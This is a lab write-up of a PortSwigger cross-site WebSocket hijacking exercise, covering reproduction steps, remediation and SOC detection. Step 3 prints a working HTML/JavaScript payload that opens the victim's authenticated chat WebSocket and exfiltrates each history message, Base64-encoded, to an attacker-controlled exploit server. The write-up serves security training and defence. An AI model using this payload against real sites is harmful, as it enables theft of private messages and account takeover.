# WebSocket — Cross-Site WebSocket Hijacking

| Field | Detail |
|---|---|
| Lab | Cross-site WebSocket hijacking |
| Platform | PortSwigger Web Security Academy |
| Vulnerability | Cross-Site WebSocket Hijacking (CSWSH) — the chat WebSocket handshake is authenticated only by the session cookie, with no Origin check and no CSRF token, so a malicious page can open a WebSocket to the chat inside the victim's browser and read the victim's chat history |
| CWE | CWE-1385: Missing Origin Validation in WebSockets |
| Severity | High |
| Date | 16 December 2026 |
| Author | Md Jahidur Rahman Jahid |

## Summary

The shop's live chat runs over a WebSocket. Opening the
chat starts with a normal HTTP handshake request to
`/chat`, and the server decides who you are from the
session cookie on that request — nothing else. There is
no CSRF token in the handshake, and the server does not
check the `Origin` header, which says which website the
connection came from.

That matters because the same-origin policy does not
stop a web page from opening a WebSocket to another
site. Any page the victim visits can run JavaScript that
opens `wss://[lab].web-security-academy.net/chat`, and
the victim's browser attaches the victim's session
cookie to the handshake automatically. The server sees a
valid cookie and accepts the connection as the victim —
even though the page that opened it belongs to the
attacker. This is CSRF applied to a WebSocket handshake,
which is why it is called cross-site WebSocket
hijacking.

Once the connection is open, the attacker script sends
the same `READY` message the real chat page sends, the
server replies with the victim's full chat history, and
the script forwards every message to a server the
attacker controls. In this lab the history contained
the victim's password, which the support agent had sent
in the chat — enough to log in as the victim.

## Steps to Reproduce

1. Open the lab, log in, and click **Live chat**. Chat
   with the agent (Hal Pline), then reload the page and
   watch **Proxy → WebSockets history** in Burp. When
   the chat connects, the page sends a 5-byte message:

```
READY
```

   The server answers by replaying the whole chat
   history, one JSON message at a time:

```json
{"user":"Hal Pline","content":"Hello, how can I help?"}
{"user":"You","content":"I forgot my password"}
```

   So `READY` on an authenticated connection is all it
   takes to get the history. In **Proxy → HTTP history**,
   the handshake request (`GET /chat`, `Upgrade:
   websocket`) carries only the session cookie — no CSRF
   token, nothing tying it to the shop's own page.

2. Build the exploit. The attack flow: host a page with
   a script on the exploit server, send the victim the
   link, and when the victim's browser loads it, the
   script opens a WebSocket to the chat (the victim's
   cookie rides along), sends `READY`, and forwards
   every history message back to the attacker.

3. Write the script. Instead of Burp Collaborator, this
   version exfiltrates to the exploit server itself:
   each message is Base64-encoded with `btoa()` so it
   survives inside a URL query string, then fetched
   from the exploit server, where it lands in the access
   log.

```html
<script>
var ws = new WebSocket(
    "wss://[lab-id].web-security-academy.net/chat"
);

ws.onopen = function () {
    ws.send("READY")
};

ws.onmessage = function(event) {
    fetch("https://[exploit-server]/exploit?message=" +
        btoa(event.data)
    );
};
</script>
```

   Note the `wss://` protocol — the WebSocket
   constructor only accepts `ws://` or `wss://`, and the
   lab runs over HTTPS, so it must be the secure form.

4. Failed attempt: the first version of the script was
   missing the `/chat` path at the end of the WebSocket
   URL — it pointed at the site root instead of the chat
   endpoint. The exploit server log showed the victim
   loading the exploit page, but no `?message=` request
   ever came back, because the WebSocket never reached
   the chat and `onmessage` never fired. Comparing the
   URL against the handshake in Burp found the missing
   path. Adding `/chat` fixed it.

5. Store the fixed script on the exploit server and
   click **Deliver exploit to victim**. The access log
   fills with requests from the victim: first the
   exploit page load, then one
   `GET /exploit?message=...` per chat message, each
   carrying a Base64-encoded history entry.

6. Copy the `message` values into Burp **Decoder** and
   Base64-decode them. The victim's full chat history
   comes back — including the message where Hal Pline
   sent the victim (carlos) his password after he said
   he had forgotten it. The password value is redacted
   in the screenshots below.

7. Log in as `carlos` with the recovered password. The
   lab is solved.

Why it works: three things together. First, the
handshake is authenticated by cookie alone, and browsers
attach cookies automatically — the victim never has to
approve anything. Second, the server does not validate
the `Origin` header, so it cannot tell the connection
came from the attacker's page instead of its own.
Third, unlike reading an HTTP response cross-origin,
which the same-origin policy blocks, a WebSocket gives
the page that opened it full two-way access — the
attacker script can both send `READY` and read every
reply. The chat history then does the damage: it held a
live password.

## Evidence

Recon: Burp's WebSockets history next to the live chat.
The 5-byte `READY` message to the server is what makes
the server replay the chat history.

![WebSockets history showing the READY message and the live chat](Images/websocket-lab3-websockets-history.png)

The attack flow: create the payload page, send the
victim the link, the victim's browser opens the
WebSocket with their session cookie, sends `READY`,
receives the chat history, and forwards it to the
attacker's server.

![Diagram of the cross-site WebSocket hijacking attack flow](Images/websocket-lab3-attack-diagram.png)

The exploit server access log after delivery: the
victim loads the exploit, then one
`GET /exploit?message=...` request arrives per chat
message, each carrying a Base64-encoded history entry.
The password-bearing value is redacted.

![Exploit server log showing exfiltrated chat messages arriving from the victim](Images/websocket-lab3-exploit-log.png)

The Base64 values decoded in Burp Decoder — the
victim's full chat history, including Hal Pline sending
carlos his password. The password and its encoded form
are redacted.

![Decoded chat history in Burp Decoder with the password redacted](Images/websocket-lab3-decoded-history.png)

Close-up of the message where the agent sent the
password (redacted).

![Close-up of the agent message containing the password, redacted](Images/websocket-lab3-password-recovered.png)

Logged in as carlos with the recovered password — the
lab marked itself solved.

![Solved banner on carlos's account page](Images/websocket-lab3-solved-carlos.png)

## Impact

An attacker who can get a logged-in victim to visit a
malicious page can:

- Open an authenticated WebSocket as the victim and
  read everything the server sends over it — here, the
  full chat history.
- Steal secrets shared in the chat, such as the
  password in this lab, and take over the victim's
  account.
- Send messages as the victim — impersonate them to
  support staff or other users, and perform any action
  the WebSocket connection allows.

## Remediation

- Validate the `Origin` header on the WebSocket
  handshake against an allowlist of your own domains,
  and reject the handshake if it does not match. This
  is the direct fix for CSWSH.
- Require an unpredictable CSRF token for the handshake
  (for example in the URL query string, verified
  server-side), so a cross-site page that cannot read
  the token cannot open an authenticated connection.
- Set the session cookie `SameSite=Strict` (or `Lax` as
  a partial defence) so the browser withholds it on
  cross-site requests.
- Never send passwords or other secrets over chat.
  Support agents should use a proper password-reset
  flow, so even a leaked chat history holds nothing
  worth stealing.

## Detection (SOC)

- Alert on WebSocket handshake requests where the
  `Origin` header is present and does not match the
  site's own domain — a chat connection opened from a
  foreign page is the CSWSH signature.
- Alert on chat-history replays (`READY` or equivalent)
  from sessions whose handshake came from an unusual
  Origin, referer, or user-agent pattern.
- Alert on bulk history reads: one session pulling the
  full conversation history repeatedly, or immediately
  after a cross-site page load.
- Watch for credentials appearing in chat transcripts
  (password-shaped strings sent by agents) — that is a
  process failure worth flagging even without an attack.

## References

- PortSwigger lab — Cross-site WebSocket hijacking: https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking/lab
- PortSwigger — WebSockets: https://portswigger.net/web-security/websockets
- CWE-1385: https://cwe.mitre.org/data/definitions/1385.html
